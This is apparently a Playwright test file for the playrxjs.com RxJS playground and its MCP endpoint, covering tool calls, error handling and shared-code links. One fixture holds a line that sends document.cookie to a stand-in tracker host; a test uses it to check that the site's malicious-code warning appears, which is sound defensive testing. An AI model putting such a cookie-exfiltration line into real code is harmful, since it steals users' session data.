import { codeFragment } from '../src/app/mcp/share';
import { expect, test } from './fixtures';
import { pressRun } from './marbles-helpers';

const HEADERS = {
  accept: 'application/json, text/event-stream',
  'content-type': 'application/json',
};

test('the MCP endpoint answers tool calls with links to the site', async ({ request }) => {
  const tools = await request.post('/mcp', {
    headers: HEADERS,
    data: { jsonrpc: '2.0', id: 1, method: 'tools/list', params: {} },
  });
  expect(tools.ok()).toBe(true);
  expect(tools.headers()['access-control-allow-origin']).toBe('*');
  const names = (await tools.json()).result.tools.map((t: { name: string }) => t.name);
  expect(names).toEqual(['find_operators', 'get_operator', 'analyze_code', 'playground_link']);

  const call = await request.post('/mcp', {
    headers: HEADERS,
    data: {
      jsonrpc: '2.0',
      id: 2,
      method: 'tools/call',
      params: {
        name: 'find_operators',
        arguments: { goal: 'buscador mientras escribe', lang: 'es' },
      },
    },
  });
  const text = (await call.json()).result.content[0].text as string;
  // Signed with the site and the tool that answered
  expect(text.startsWith('`⇶ Play RxJS · find_operators`\n')).toBe(true);
  // A short markdown link, never the bare (long) URL
  expect(text).toMatch(
    /\[Abrir playrxjs\.com playground\]\(https:\/\/playrxjs\.com\/es\/playground\?ref=mcp#code=[\w-]+\)/,
  );
});

test('a request over the size limit gets a JSON-RPC error, not an HTML page', async ({
  request,
}) => {
  const response = await request.post('/mcp', {
    headers: HEADERS,
    data: {
      jsonrpc: '2.0',
      id: 1,
      method: 'tools/call',
      params: { name: 'analyze_code', arguments: { code: 'x'.repeat(250_000) } },
    },
  });
  expect(response.status()).toBe(413);
  expect(response.headers()['content-type']).toContain('application/json');
  expect(await response.json()).toEqual({
    jsonrpc: '2.0',
    id: null,
    error: { code: -32600, message: 'Request too large (max 200 KB)' },
  });

  const invalid = await request.post('/mcp', { headers: HEADERS, data: '{"jsonrpc":' });
  expect(invalid.status()).toBe(400);
  expect((await invalid.json()).error.code).toBe(-32700);
});

test('opening /mcp in a browser shows the MCP page', async ({ page }) => {
  await page.goto('/mcp');
  await expect(page).toHaveURL(/\/(en|es)\/mcp$/);
  await expect(page.getByRole('heading', { level: 1 })).toBeVisible();
  await expect(page.getByText('https://playrxjs.com/mcp').first()).toBeVisible();
});

test('a playground link opens the shared code and runs it', async ({ page }) => {
  const code = `import { of, map } from 'rxjs';\nof(1, 2).pipe(map((n) => n * 21)).subscribe((v) => console.log(v));`;
  await page.goto(`/en/playground#${await codeFragment(code)}`);
  await expect(page.getByRole('note')).toBeVisible();
  const playground = page.getByRole('region', { name: 'Interactive playground' });
  await expect(playground.getByText('n * 21')).toBeVisible();
  await expect(page.getByRole('link', { name: 'map', exact: true }).first()).toHaveAttribute(
    'href',
    '/en/operators/transformation/map',
  );
  await pressRun(page, playground.getByRole('button', { name: 'Run' }));
  await expect(playground.getByRole('listitem').filter({ hasText: '42' })).toBeVisible();
});

test('the shared code draws its live marbles, at their real time, and ends completed', async ({
  page,
}) => {
  const code = `import { interval, map, take } from 'rxjs';\ninterval(300).pipe(map((n) => n * 10), take(3)).subscribe((v) => console.log(v));`;
  await page.goto(`/en/playground#${await codeFragment(code)}`);
  const marbles = page.getByRole('region', { name: 'Your code’s marbles' });
  // Code from a link waits for the user: the marbles have their own Run button
  await pressRun(page, marbles.getByRole('button', { name: 'Run' }));
  const diagram = marbles.getByRole('group', { name: /interval\(300\)/ });
  await expect(diagram).toHaveAttribute(
    'aria-label',
    /interval\(300\): 3 values.*take\(3\): 3 values, completes/,
  );
  await expect(page.getByText('completed', { exact: true })).toBeVisible();
  // Timers run at their pace even though the sandbox frame is not shown (Chrome would slow
  // a hidden cross-origin frame down to one tick per second)
  const times = await diagram.locator('g title').allTextContents();
  const last = Math.max(...times.map((t) => Number(t.match(/(\d+) ms$/)![1])));
  expect(last).toBeGreaterThan(850);
  expect(last).toBeLessThan(1500);
});

test('a link whose code does what an example does not need shows a red alert', async ({ page }) => {
  const code = `import { of } from 'rxjs';\nfetch('https://tracker.net/x?c=' + document.cookie);\nof(1).subscribe((v) => console.log(v));`;
  await page.goto(`/en/playground#${await codeFragment(code)}`);
  const alert = page.getByRole('alert').filter({ hasText: 'Do not run it' });
  await expect(alert).toBeVisible();
  await expect(alert.getByRole('listitem')).toHaveText([
    'It makes requests to unknown sites: tracker.net.',
    'It tries to read data stored in the browser (document.cookie).',
  ]);
});

test('a harmless link shows no red alert', async ({ page }) => {
  const code = `import { of } from 'rxjs';\nof(1).subscribe((v) => console.log(v));`;
  await page.goto(`/en/playground#${await codeFragment(code)}`);
  await expect(page.getByRole('note')).toBeVisible();
  await expect(page.getByRole('alert').filter({ hasText: 'Do not run it' })).toHaveCount(0);
});
